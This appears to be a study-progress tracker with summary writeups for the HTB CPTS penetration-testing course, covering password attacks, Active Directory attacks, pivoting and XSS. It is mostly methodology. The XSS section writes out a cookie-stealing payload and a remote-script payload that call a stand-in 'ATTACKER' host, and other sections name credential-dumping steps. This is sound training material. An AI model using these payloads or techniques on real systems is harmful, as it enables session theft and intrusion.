# CPTS Path - Progress Summary & Writeups

## Overall Status

Current estimated progress: **~72-74%**

Last updated: 2026-10-03

---

## Module Status Table

| # | Module | Progress | Notes |
|---|--------|----------|-------|
| 1 | Penetration Testing Process | 100% | COMPLETE |
| 2 | Getting Started | 100% | COMPLETE |
| 3 | Introduction to Networking | 100% | COMPLETE |
| 4 | Linux Fundamentals | 100% | COMPLETE |
| 5 | Windows Fundamentals | 100% | COMPLETE |
| 6 | Introduction to Windows CLI | 100% | COMPLETE |
| 7 | Introduction to Active Directory | 100% | COMPLETE |
| 8 | Introduction to Web Applications | 100% | COMPLETE |
| 9 | Web Requests | 100% | COMPLETE |
| 10 | Network Enumeration with Nmap | 100% | COMPLETE |
| 11 | Footprinting (112) | ~95% | 1 section remaining: IPMI (1245) - target-dependent |
| 12 | Information Gathering - Web Edition | 100% | COMPLETE |
| 13 | File Transfers | 100% | COMPLETE (user completed) |
| 14 | Vulnerability Assessment | 100% | COMPLETE |
| 15 | Shells & Payloads (115) | ~94% | 1 section remaining: Live Engagement (1139) - target-dependent |
| 16 | Using the Metasploit Framework | 100% | COMPLETE |
| 17 | Password Attacks (147) | ~65% | SAM/LSASS/NTDS.dit/CredHuntLinux marked complete. Remaining sections target-dependent |
| 18 | Attacking Common Services | 100% | COMPLETE (user completed manually) |
| 19 | Pivoting, Tunneling & Port Forwarding (158) | 100% | COMPLETE |
| 20 | AD Enumeration & Attacks (143) | ~61% | 14 sections remaining, all target-dependent |
| 21 | Using Web Proxies | 100% | COMPLETE |
| 22 | Attacking Web Applications with Ffuf | 100% | COMPLETE |
| 23 | Login Brute Forcing | 100% | COMPLETE |
| 24 | SQL Injection Fundamentals | 100% | COMPLETE |
| 25 | SQLMap Essentials | 100% | COMPLETE |
| 26 | Cross-Site Scripting (XSS) (103) | 100% | COMPLETE |
| 27 | File Inclusion | 100% | COMPLETE |
| 28 | File Upload Attacks | 100% | COMPLETE |
| 29 | Command Injections | 100% | COMPLETE |
| 30 | Web Attacks (134) | 100% | COMPLETE |
| 31 | Attacking Common Applications (113) | ~6% | 31 sections remaining, mostly target-dependent |
| 32 | Linux Privilege Escalation (51) | ~39% (11/28) | 17 sections remaining, all target-dependent |
| 33 | Windows Privilege Escalation (67) | ~21% (7/33) | 26 sections remaining, all target-dependent |
| 34 | Documentation & Reporting (162) | ~56% | 3 sections remaining (1534, 1536 have reveal issues; 1572 is practice lab). Marked 1538 + 1535 complete this session |
| 35 | Attacking Enterprise Networks (163) | ~29% | 10 sections target-dependent |

---

## Per-Module Writeups

---

### 11. Footprinting

**Key Concepts:**
Enumeration methodology divided into three levels: Infrastructure-based, Host-based, and OS-based enumeration. The process follows six layers: Internet Presence, Gateway, Accessible Services, Processes, Privileges, and OS Setup.

**Enumeration Layers:**

| Layer | Description | What to Look For |
|-------|-------------|-----------------|
| 1. Internet Presence | External infrastructure identification | Domains, subdomains, vHosts, ASN, netblocks, cloud instances |
| 2. Gateway | Security measures mapping | Firewalls, DMZ, IPS/IDS, EDR, proxies, VPN |
| 3. Accessible Services | Interface and service identification | Service type, config, port, version |
| 4. Processes | Internal process mapping | PID, processed data, tasks, source/destination |
| 5. Privileges | Permission identification | Groups, users, permissions, restrictions |
| 6. OS Setup | Internal component analysis | OS type, patch level, config files, sensitive files |

**Key Techniques:**
- Domain information via SSL certificates (crt.sh), Shodan, DNS records (dig ANY)
- Infrastructure enumeration: IANA, ARIN, RIPE, BGP Toolkit
- Cloud resource enumeration and staff OSINT

**Remaining:** 1 section - IPMI (section 1245), target-dependent

---

### 17. Password Attacks

**Key Concepts:**
Authentication fundamentals (something you know, have, are). Covers Linux credential storage (/etc/shadow, /etc/passwd formats with hash type IDs), Windows authentication (LSA, LSASS, SAM, Credential Manager, NTDS.dit), and various cracking/attack techniques.

**Section Summaries:**

**Linux Credential Storage:**
- Shadow file format: username, encrypted password (hash ID + salt + hash), age parameters
- Hash type IDs: $1$ (MD5), $2a$ (Blowfish), $5$ (SHA-256), $6$ (SHA-512), $y$ (Yescrypt), $7$ (Scrypt)
- Passwd file: user info with 'x' redirecting to shadow

**Windows Authentication:**
- LSA subsystem manages local security and authentication
- LSASS (lsass.exe) handles authentication packages: Lsasrv.dll, Msv1_0.dll, Samsrv.dll, Kerberos.dll, Netlogon.dll, Ntdsa.dll
- SAM database at %SystemRoot%/system32/config/SAM stores local password hashes (LM/NTLM)
- NTDS.dit on DCs stores domain-wide user accounts, groups, computer accounts, GPOs

**Cracking Tools and Modes:**
- John the Ripper: single crack mode, wordlist mode, incremental mode
- Supports AFS, Blowfish, DES, Kerberos, LM, NTLM, SHA-crypt and many more
- Specialized crackers: keepass2john, bitlocker2john for file-based passwords
- Hashcat for GPU-accelerated cracking (mode 13100 for Kerberos, 22100 for BitLocker, 1000 for NTLM, 5600 for NTLMv2)

**Remote Password Attacks:**
- WinRM via CrackMapExec and Evil-WinRM
- SSH via Hydra
- RDP via Hydra and xfreerdp
- SMB via Hydra and CrackMapExec

**Password Mutations:**
- Rule-based mutations using Hashcat rules for generating password variations
- Custom wordlist generation from target context

**Local Attacks:**
- Attacking SAM: extract and crack local hashes
- Attacking LSASS: dump process memory for credentials
- NTDS.dit: domain-wide hash extraction via secretsdump.py
- Credential Hunting in Windows: searching for stored credentials, config files
- Linux credential hunting: log files, config files, history files

**Pass-the-Hash:**
- PtH from Linux using Impacket psexec.py with -hashes flag
- PtH from Windows using Mimikatz (sekurlsa::pth) and Invoke-TheHash (SMB/WMI)
- PtH for lateral movement without cracking

**Pass-the-Ticket:**
- Kerberos ticket extraction and reuse
- Keytab vs ccache file differences on Linux

**Lab Walkthroughs (approach only):**

*Network Services:* Enumerated services with nmap, identified running protocols, used Hydra/CrackMapExec for credential testing against SSH, SMB, RDP, WinRM. Credential reuse across services was a recurring theme.

*Password Mutations:* Generated mutated password lists using Hashcat rules from contextual information (company names, years, special characters). Applied custom rules for common password patterns.

*Password Reuse / Default Passwords:* Tested discovered credentials across multiple services. Used LaZagne for automated credential harvesting.

*Attacking SAM:* Used reg.exe to save SAM/SYSTEM/SECURITY hives, then secretsdump.py for offline extraction. Applied CrackMapExec with --sam flag for remote extraction.

*Attacking LSASS:* Dumped LSASS process memory, extracted credentials using Mimikatz or pypykatz.

*NTDS.dit:* Used secretsdump.py with -just-dc flag against domain controllers. VSS (Volume Shadow Copy) method for accessing locked NTDS.dit.

*Hard Lab:* Multi-stage attack involving SMB share enumeration to find credentials, brute-forcing RDP with mutated passwords, extracting KeePass database (keepass2john), discovering BitLocker-encrypted VHD, mounting and decrypting VHD (bitlocker2john + dislocker), extracting SAM/SYSTEM from backup, cracking administrator NTLM hash, gaining full access.

**Remaining:** Multiple target-dependent sections for hands-on labs

---

### 18. Attacking Common Services

**Key Concepts:**
Internal service enumeration and exploitation across SMB, FTP, SQL (MSSQL/MySQL), RDP, DNS, and Email services. Follows Source > Process > Privileges > Destination attack model.

**Section Summaries:**

**SMB Attacks:**
- Windows: net use for share mapping, dir for file searching, findstr for content searching
- Linux: mount -t cifs for share mounting, smbclient for interaction, find/grep for searching
- Null session testing with smbclient -N, smbmap, rpcclient, enum4linux-ng
- CrackMapExec for password spraying, hash extraction (--sam), Pass-the-Hash
- NTLM relay attacks using impacket-ntlmrelayx

**SQL Database Attacks:**
- MSSQL (TCP/1433, hidden mode TCP/2433) and MySQL (TCP/3306)
- Authentication modes: Windows integrated vs Mixed mode
- Connecting via mysql client, sqlcmd, sqsh, mssqlclient.py
- Enabling xp_cmdshell for OS command execution
- SQL impersonation (EXECUTE AS LOGIN) for privilege escalation
- Linked server exploitation using OPENROWSET for file reading

**RDP Attacks:**
- Password spraying with Crowbar and Hydra
- Session hijacking using tscon.exe with SYSTEM privileges
- PsExec or Mimikatz to escalate to SYSTEM for hijacking

**FTP Attacks:**
- Anonymous authentication testing
- Brute-forcing with Hydra
- Credential reuse across FTP, SSH, and other services

**DNS Attacks:**
- Zone transfer attempts, subdomain enumeration
- DNS-based information gathering

**Email Service Attacks:**
- SMTP enumeration and credential testing

**Skills Assessment Walkthroughs (approach only):**

*Easy:* Nmap scan revealed multiple services. Enumerated SMB shares anonymously, found credentials in accessible directories. Credential reuse across services to gain access.

*Medium:* Multi-service enumeration (SSH, FTP on non-standard port). Used Hydra for SSH brute-forcing with custom wordlists. Discovered valid credentials, then tested credential reuse on FTP (ProFTPD on port 2121) to find target files.

*Hard:* Windows target with SMB, MSSQL, RDP. Enumerated SMB Home share to find credential files across IT user directories. Brute-forced RDP credentials using Hydra. Connected to MSSQL, performed SQL impersonation to escalate privileges, exploited linked servers, used OPENROWSET to read files on remote system.

**Status:** COMPLETE

---

### 19. Pivoting, Tunneling & Port Forwarding

**Key Concepts:**
Moving through compromised networks by pivoting through hosts with multiple network interfaces. Covers tunneling (encapsulating traffic in other protocols) and lateral movement techniques.

**Section Summaries:**

**SSH Local Port Forwarding:**
- Forward remote service to local port: `ssh -L localport:localhost:remoteport user@target`
- Multiple port forwards in single SSH session: add additional -L flags
- Verify with netstat or nmap against localhost

**Dynamic Port Forwarding (SOCKS):**
- Create SOCKS proxy: `ssh -D 9050 user@target`
- Configure proxychains (/etc/proxychains.conf) with `socks4 127.0.0.1 9050`
- Route tools through proxy: `proxychains nmap`, `proxychains xfreerdp`
- Nmap through proxychains limited to TCP connect scans (-sT), must use -Pn

**Remote/Reverse Port Forwarding:**
- Forward from target back to attacker for tool access
- Useful when direct connection from attacker is blocked

**Meterpreter Tunneling:**
- Autoroute for automatic pivoting through Meterpreter sessions
- Port forwarding within Meterpreter framework

**Windows Pivoting Tools:**
- plink.exe (PuTTY command-line) for SSH tunneling from Windows
- Windows Netsh for port forwarding

**Sshuttle:**
- VPN-like SSH tunneling that automatically routes traffic
- Simpler than manual SOCKS proxy setup

**Rpivot:**
- Web server pivoting tool for SOCKS proxy through web servers
- Useful when only HTTP/HTTPS traffic is allowed

**Chisel:**
- SOCKS5 tunneling tool, single binary for client/server
- Works on both Linux and Windows

**DNS Tunneling (Dnscat2):**
- Tunnel traffic through DNS queries
- Useful when only DNS traffic is allowed outbound

**ICMP Tunneling:**
- Tunnel through ICMP (ping) packets using ptunnel-ng
- Bypass firewalls that only block TCP/UDP

**SocksOverRDP:**
- DVC-based tunneling through RDP sessions
- Uses Proxifier on Windows for SOCKS proxy routing
- Register plugin DLL, connect RDP, run server on target, route through 127.0.0.1:1080

**Skills Assessment (approach only):**
- Compromised web server, obtained SSH credentials from user home directory
- Established dynamic port forwarding through SSH to reach internal network (172.16.5.0/24 and 172.16.6.0/24)
- Used proxychains for nmap scanning and RDP connections to internal hosts
- Multi-hop pivoting: webserver > first pivot (RDP) > second pivot
- Used Mimikatz on compromised Windows hosts for credential extraction
- Network sweeps using ping loops from Windows (for /L) and Linux (bash for loop)
- Enumerated multiple network segments, discovered additional hosts, chained RDP sessions
- Accessed domain controller through multi-hop pivot chain

**Status:** COMPLETE

---

### 20. AD Enumeration & Attacks

**Key Concepts:**
Comprehensive Active Directory attack methodology covering enumeration, credential attacks, privilege escalation, and domain dominance. Assessment scenario uses INLANEFREIGHT.LOCAL domain with child domain LOGISTICS.INLANEFREIGHT.LOCAL and cross-forest trust to FREIGHTLOGISTICS.LOCAL.

**Core Toolset:**

| Category | Tools |
|----------|-------|
| Enumeration | PowerView/SharpView, BloodHound + SharpHound/BloodHound.py, Kerbrute, windapsearch, ldapsearch, enum4linux-ng |
| Credential Attacks | Responder, Inveigh, CrackMapExec, Hashcat, Mimikatz, secretsdump.py |
| Kerberos Attacks | Rubeus, GetUserSPNs.py, GetNPUsers.py |
| Lateral Movement | psexec.py, wmiexec.py, evil-winrm, Impacket toolkit |
| Exploitation | noPac.py, CVE-2021-1675.py (PrintNightmare), PetitPotam.py, ntlmrelayx.py |
| Misc | Snaffler, smbmap, smbserver.py, ADRecon, PingCastle, Group3r |

**Attack Phases Covered:**

**1. External Recon:** DNS enumeration (dig ANY), identifying domains, subdomains, records. Gathering email formats, breach data, LinkedIn OSINT.

**2. Initial Enumeration:** Network scanning (fping, nmap), LLMNR/NBT-NS poisoning (Responder, Inveigh), Kerbrute for user enumeration.

**3. Password Attacks:** Password policy enumeration via rpcclient, enum4linux, ldapsearch, CrackMapExec. Password spraying with Kerbrute, CrackMapExec, DomainPasswordSpray.ps1. Careful approach to avoid lockouts.

**4. Security Controls Enumeration:** Windows Defender status (Get-MpComputerStatus), AppLocker policies, PowerShell Language Mode, LAPS enumeration (LAPSToolkit).

**5. Credentialed Enumeration:** From Linux using CrackMapExec (--users, --groups, --shares, spider_plus), smbmap, rpcclient, windapsearch, BloodHound.py. From Windows using PowerView cmdlets (Get-DomainUser, Get-DomainGroup, Get-DomainComputer, Find-InterestingDomainAcl, etc.), SharpHound, Snaffler for share hunting.

**6. Living Off the Land:** AD PowerShell module (Get-ADDomain, Get-ADUser, Get-ADTrust, Get-ADGroup), WMI commands, net commands, dsquery with LDAP filters for finding disabled accounts and hidden information.

**7. Kerberoasting:** From Linux using GetUserSPNs.py to request TGS tickets. From Windows using Rubeus (/kerberoast, /stats, /ldapfilter), PowerView (Get-DomainSPNTicket), Mimikatz. Crack with Hashcat -m 13100. Check msDS-SupportedEncryptionTypes for RC4 vs AES.

**8. ACL Abuse:** Enumerate with Find-InterestingDomainAcl, map SIDs to permissions. Chain: ForceChangePassword > Add to group > Set fake SPN > Kerberoast > Clean up. Use PSCredential objects for authenticated operations.

**9. DCSync:** Verify replication rights (Replication-Get ACEs), execute with secretsdump.py (-just-dc, -use-vss) or Mimikatz (lsadump::dcsync).

**10. Privileged Access:** RDP/WinRM enumeration (Get-NetLocalGroupMember), PowerUpSQL for SQL server enumeration, mssqlclient.py with xp_cmdshell.

**11. NoPac (CVE-2021-42278/42287):** Scanner.py to check vulnerability, exploit for SYSTEM shell or DCSync.

**12. PrintNightmare (CVE-2021-1675):** Check MS-RPRN/MS-PAR exposure, create DLL payload with msfvenom, host via SMB, execute exploit.

**13. PetitPotam:** NTLM relay to ADCS web enrollment, coerce DC authentication, obtain certificate, request TGT, DCSync.

**14. Trust Attacks - Child to Parent:** Extract child domain KRBTGT hash, create Golden Ticket with extra-sid (Enterprise Admins SID from parent), escalate across trust. Tools: Mimikatz, Rubeus, ticketer.py, raiseChild.py (automated).

**15. Trust Attacks - Cross-Forest:** Enumerate SPNs across forest trust, Kerberoast cross-forest accounts, enumerate foreign group memberships.

**Lab Q&A Walkthrough (approach only):**
- External recon: DNS ANY query to find TXT records
- Domain enumeration: SMB null sessions, RPC enumeration for user/group data
- Credentialed enum: CrackMapExec for group membership counts, BloodHound for Kerberoastable account mapping (13 found in lab)
- Security controls: Get-MpComputerStatus for AV version, net localgroup for admin membership
- Living off the land: dsquery with LDAP filters to find disabled admin accounts, dsget for sAMAccountName resolution, net user for description field data
- Share hunting: Snaffler found web.config with SQL connection strings containing credentials

**Remaining:** 14 target-dependent sections

---

### 26. Cross-Site Scripting (XSS)

**Key Concepts:**
Client-side vulnerability exploiting insufficient input sanitization to execute JavaScript in victim browsers. Risk rating: low impact + high probability = medium risk.

**XSS Types:**

| Type | Description |
|------|-------------|
| Stored (Persistent) | Input stored in backend DB, executed on page retrieval. Most critical. |
| Reflected (Non-Persistent) | Input displayed after server processing, not stored. Requires victim to click crafted link. |
| DOM-based | Processed entirely client-side, never reaches backend. Uses client-side parameters/anchors. |

**Key Payloads and Techniques:**
- Basic: `<script>alert(window.origin)</script>`, `<plaintext>`, `<script>print()</script>`
- HTML-based: `<img src="" onerror=alert(window.origin)>`
- Page manipulation: changing background, title, innerHTML, removing elements
- Cookie stealing: `<script>new Image().src='http://ATTACKER/index.php?c='+document.cookie</script>`
- Remote script loading: `<script src="http://ATTACKER/script.js"></script>`
- Discovery: XSStrike for automated parameter testing

**Tools:** XSStrike, netcat listener, PHP server for receiving exfiltrated data

**Status:** COMPLETE

---

### Additional Completed Modules (Summary)

**File Transfers (13):** Covers upload/download techniques across Windows (PowerShell, certutil, bitsadmin) and Linux (wget, curl, SCP, base64 encoding). Living-off-the-land approaches for environments with limited tooling.

**Information Gathering (12):** Web edition covering passive and active reconnaissance, WHOIS, DNS enumeration, subdomain discovery, web crawling, technology fingerprinting.

**Vulnerability Assessment (14):** Methodology for identifying and classifying vulnerabilities, using Nessus/OpenVAS, manual verification techniques.

**Login Brute Forcing (23):** Hydra, Medusa, CrackMapExec for service-specific brute forcing. Custom wordlist generation, rate limiting awareness, default credential testing.

**SQL Injection (24):** Union-based, blind (boolean and time-based), error-based injection. MySQL/MSSQL specifics, reading/writing files via SQLi, WAF bypass techniques.

**Using the Metasploit Framework (16):** Module types (exploits, auxiliary, post), msfconsole workflow, payload generation with msfvenom, Meterpreter sessions, pivoting through sessions.

---

## Remaining Work

### Target-Dependent Sections Still Needing Completion

**Footprinting (Module 112):**
- IPMI enumeration (Section 1245)

**Shells & Payloads (Module 115):**
- Live Engagement (Section 1139)

**Password Attacks (Module 147):**
- Multiple target-dependent lab sections remaining
- Credential Hunting in Linux (hands-on)
- Protected Files/Archives cracking (hands-on)
- Password Attacks Lab - remaining exercises

**AD Enumeration & Attacks (Module 143) - 14 sections remaining:**
- Kerberoasting from Linux (hands-on target exercises)
- Kerberoasting from Windows (hands-on target exercises)
- ACL Abuse Tactics (hands-on)
- DCSync attack execution (hands-on)
- Privileged Access exploitation (hands-on)
- NoPac exploitation (hands-on)
- PrintNightmare exploitation (hands-on)
- PetitPotam attack chain (hands-on)
- Miscellaneous Misconfigurations (hands-on)
- Group Policy attacks (hands-on)
- ASREPRoasting (hands-on)
- Trust Relationships - Child to Parent (hands-on)
- Trust Relationships - Cross-Forest (hands-on)
- Skills Assessment (hands-on)

**Attacking Common Applications (Module 113) - 31 sections remaining:**
- Nearly the entire module (only ~6% complete)
- Covers: WordPress, Joomla, Drupal, Tomcat, Jenkins, Splunk, PRTG, osTicket, GitLab, and more
- All sections are target-dependent

**Documentation & Reporting (Module 162) - 5 sections remaining:**
- Report writing sections
- Sample report creation
- Notetaking methodology

**Attacking Enterprise Networks (Module 163) - 10 sections remaining:**
- Full enterprise penetration test simulation
- Multi-stage attack chain exercises
- All target-dependent

**Linux Privilege Escalation (Module 51) - 17 sections remaining:**
- 11/28 complete (~39%)
- Remaining: Environment Enumeration, Linux Services & Internals Enumeration, Path Abuse, Escaping Restricted Shells, Special Permissions, Sudo Rights Abuse, Capabilities, Vulnerable Services, Cron Job Abuse, LXD, Docker, Logrotate, Sudo, Polkit, Dirty Pipe, Miscellaneous Techniques, Skills Assessment
- All target-dependent

**Windows Privilege Escalation (Module 67) - 26 sections remaining:**
- 7/33 complete (~21%)
- Remaining: Situational Awareness, Initial Enumeration, Communication with Processes, SeImpersonate/SeAssignPrimaryToken, SeDebugPrivilege, SeTakeOwnershipPrivilege, Windows Built-in Groups, Event Log Readers, DnsAdmins, Print Operators, Server Operators, UAC, Weak Permissions, Kernel Exploits, Vulnerable Services, Credential Hunting, Other Files, Further Credential Theft, Citrix Breakout, Interacting with Users, Pillaging, Miscellaneous Techniques, and more
- All target-dependent

---

## Priority Recommendations

1. **Verify PrivEsc module status** - Linux and Windows Privilege Escalation are core exam topics
2. **AD Enum & Attacks** - 14 sections remaining, but theory is well-covered. Focus on hands-on target sections
3. **Password Attacks** - Similar situation, theory solid, need target practice
4. **Attacking Common Applications** - Largest gap at ~6%, will require significant time
5. **Attacking Enterprise Networks** - Capstone module, do after other modules are solid
6. **Documentation & Reporting** - Important for exam format, relatively quick to complete
